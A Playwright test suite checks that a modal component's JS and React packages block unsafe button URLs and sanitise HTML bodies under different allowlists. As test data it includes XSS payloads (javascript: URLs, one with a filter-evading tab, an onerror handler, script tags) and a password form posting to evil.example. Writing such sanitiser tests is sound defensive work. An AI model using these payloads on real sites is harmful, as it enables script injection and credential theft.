import type { Block } from "@flows/shared";
import { expect, test, type Page } from "@playwright/test";
import { randomUUID } from "crypto";
import { mockBlocksEndpoint } from "./utils";

test.beforeEach(async ({ page }) => {
  await page.routeWebSocket(
    (url) => url.pathname === "/ws/sdk/block-updates",
    () => {},
  );
});

const getBlock = ({ body = "Modal body", url }: { body?: string; url?: string }): Block => ({
  id: randomUUID(),
  workflowId: randomUUID(),
  type: "component",
  componentType: "BasicsV2Modal",
  data: { title: "Modal title", body },
  exitNodes: [],
  slottable: false,
  propertyMeta: [
    {
      key: "primaryButton",
      type: "action",
      value: { label: "Primary button", url },
    },
  ],
});

const collectDialogs = (page: Page): string[] => {
  const dialogs: string[] = [];
  page.on("dialog", (dialog) => {
    dialogs.push(dialog.message());
    void dialog.dismiss();
  });
  return dialogs;
};

const UNSAFE_URLS = ["javascript:alert(document.domain)", " JaVa\tScRiPt:alert(document.domain)"];

const run = (packageName: string) => {
  for (const url of UNSAFE_URLS) {
    test(`${packageName} - shouldn't render unsafe button url ${JSON.stringify(url)}`, async ({
      page,
    }) => {
      const dialogs = collectDialogs(page);
      const warnings: string[] = [];
      page.on("console", (msg) => {
        if (msg.type() === "warning") warnings.push(msg.text());
      });
      await mockBlocksEndpoint(page, [getBlock({ url })]);
      await page.goto(`/${packageName}.html`);

      const modal = page.locator(".flows_basicsV2_modal_modal");
      await expect(modal).toBeVisible();
      await expect(modal.getByRole("button", { name: "Primary button" })).toBeVisible();
      await expect(modal.getByRole("link", { name: "Primary button" })).toHaveCount(0);
      await expect(page.locator("[href]").filter({ hasText: "Primary button" })).toHaveCount(0);
      expect(warnings.some((w) => w.includes("Blocked unsafe URL"))).toBe(true);

      await modal.getByRole("button", { name: "Primary button" }).click();
      await page.waitForTimeout(250);
      expect(dialogs).toEqual([]);
      await expect(page).toHaveURL(`/${packageName}.html`);
    });
  }

  test(`${packageName} - should strip forms, styles and unsafe links from body`, async ({
    page,
  }) => {
    const dialogs = collectDialogs(page);
    const body = [
      "<style>body { display: none !important }</style>",
      '<p style="position: fixed; inset: 0; background: red">Styled text</p>',
      '<form action="https://evil.example/collect" method="post">',
      '<input name="password" type="password" placeholder="Password">',
      "<textarea>Textarea text</textarea>",
      "<button>Log in</button>",
      "</form>",
      '<img src="x" onerror="alert(1)">',
      '<a href="javascript:alert(1)">Unsafe link</a>',
      '<a href="https://example.com" target="_blank">Safe link</a>',
      "<strong>Bold text</strong>",
    ].join("");
    await mockBlocksEndpoint(page, [getBlock({ body })]);
    await page.goto(`/${packageName}.html`);

    const modalBody = page.locator(".flows_basicsV2_modal_body");
    await expect(modalBody).toBeVisible();
    await expect(modalBody.locator("form, input, textarea, button, style")).toHaveCount(0);
    await expect(modalBody.locator("[style], [onerror]")).toHaveCount(0);
    await expect(modalBody.locator("strong")).toHaveText("Bold text");
    await expect(modalBody).toContainText("Styled text");

    const unsafeLink = modalBody.getByText("Unsafe link");
    await expect(unsafeLink).not.toHaveAttribute("href");
    await unsafeLink.click();

    const safeLink = modalBody.getByRole("link", { name: "Safe link" });
    await expect(safeLink).toHaveAttribute("href", "https://example.com");
    await expect(safeLink).toHaveAttribute("rel", "noopener noreferrer");

    // The <style> tag didn't hide the page
    await expect(page.locator("body")).toBeVisible();
    expect(dialogs).toEqual([]);
  });
};

run("js");
run("react");

const PRESET_BODY =
  '<div class="max-w-[400px]"><img alt="Welcome" class="rounded" src="/welcome.png" width="40" height="20">' +
  '<h2 class="text-lg">Heading</h2><p class="text-center" style="color: red">Hello</p></div>' +
  '<form><input name="password"></form><script>alert(1)</script>';

const runAllowlist = (packageName: string) => {
  test(`${packageName} - default allowlist keeps div and img without class`, async ({ page }) => {
    await mockBlocksEndpoint(page, [getBlock({ body: PRESET_BODY })]);
    await page.goto(`/${packageName}.html`);
    const modalBody = page.locator(".flows_basicsV2_modal_body");
    await expect(modalBody).toBeVisible();
    await expect(modalBody.locator("div > img")).toHaveAttribute("src", "/welcome.png");
    await expect(modalBody.locator("h2, form, input, script, [class], [style]")).toHaveCount(0);
    await expect(modalBody).toContainText("Heading");
  });

  test(`${packageName} - strict allowlist removes div and img`, async ({ page }) => {
    await mockBlocksEndpoint(page, [getBlock({ body: PRESET_BODY })]);
    await page.goto(`/${packageName}.html?htmlAllowlist=strict`);
    const modalBody = page.locator(".flows_basicsV2_modal_body");
    await expect(modalBody).toBeVisible();
    await expect(modalBody.locator("p")).toHaveText("Hello");
    await expect(modalBody.locator("div, img, h2, form, input, [class], [style]")).toHaveCount(0);
  });

  test(`${packageName} - relaxed allowlist keeps class and headings`, async ({ page }) => {
    await mockBlocksEndpoint(page, [getBlock({ body: PRESET_BODY })]);
    await page.goto(`/${packageName}.html?htmlAllowlist=relaxed`);
    const modalBody = page.locator(".flows_basicsV2_modal_body");
    await expect(modalBody).toBeVisible();
    await expect(modalBody.locator("h2.text-lg")).toHaveText("Heading");
    await expect(modalBody.locator("img.rounded")).toHaveAttribute("src", "/welcome.png");
    await expect(modalBody.locator("form, input, script, [style]")).toHaveCount(0);
  });

  test(`${packageName} - custom allowlist can't allow the hard floor`, async ({ page }) => {
    const allowlist = { p: ["style", "onclick", "class"], form: [], input: [], script: [] };
    await mockBlocksEndpoint(page, [
      getBlock({
        body: '<p class="x" style="color: red" onclick="alert(1)">Hello</p>' + PRESET_BODY,
      }),
    ]);
    await page.goto(
      `/${packageName}.html?htmlAllowlist=${encodeURIComponent(JSON.stringify(allowlist))}`,
    );
    const modalBody = page.locator(".flows_basicsV2_modal_body");
    await expect(modalBody).toBeVisible();
    await expect(modalBody.locator("p.x")).toHaveText("Hello");
    await expect(
      modalBody.locator("div, img, form, input, script, [style], [onclick]"),
    ).toHaveCount(0);
  });
};

runAllowlist("js");
runAllowlist("react");
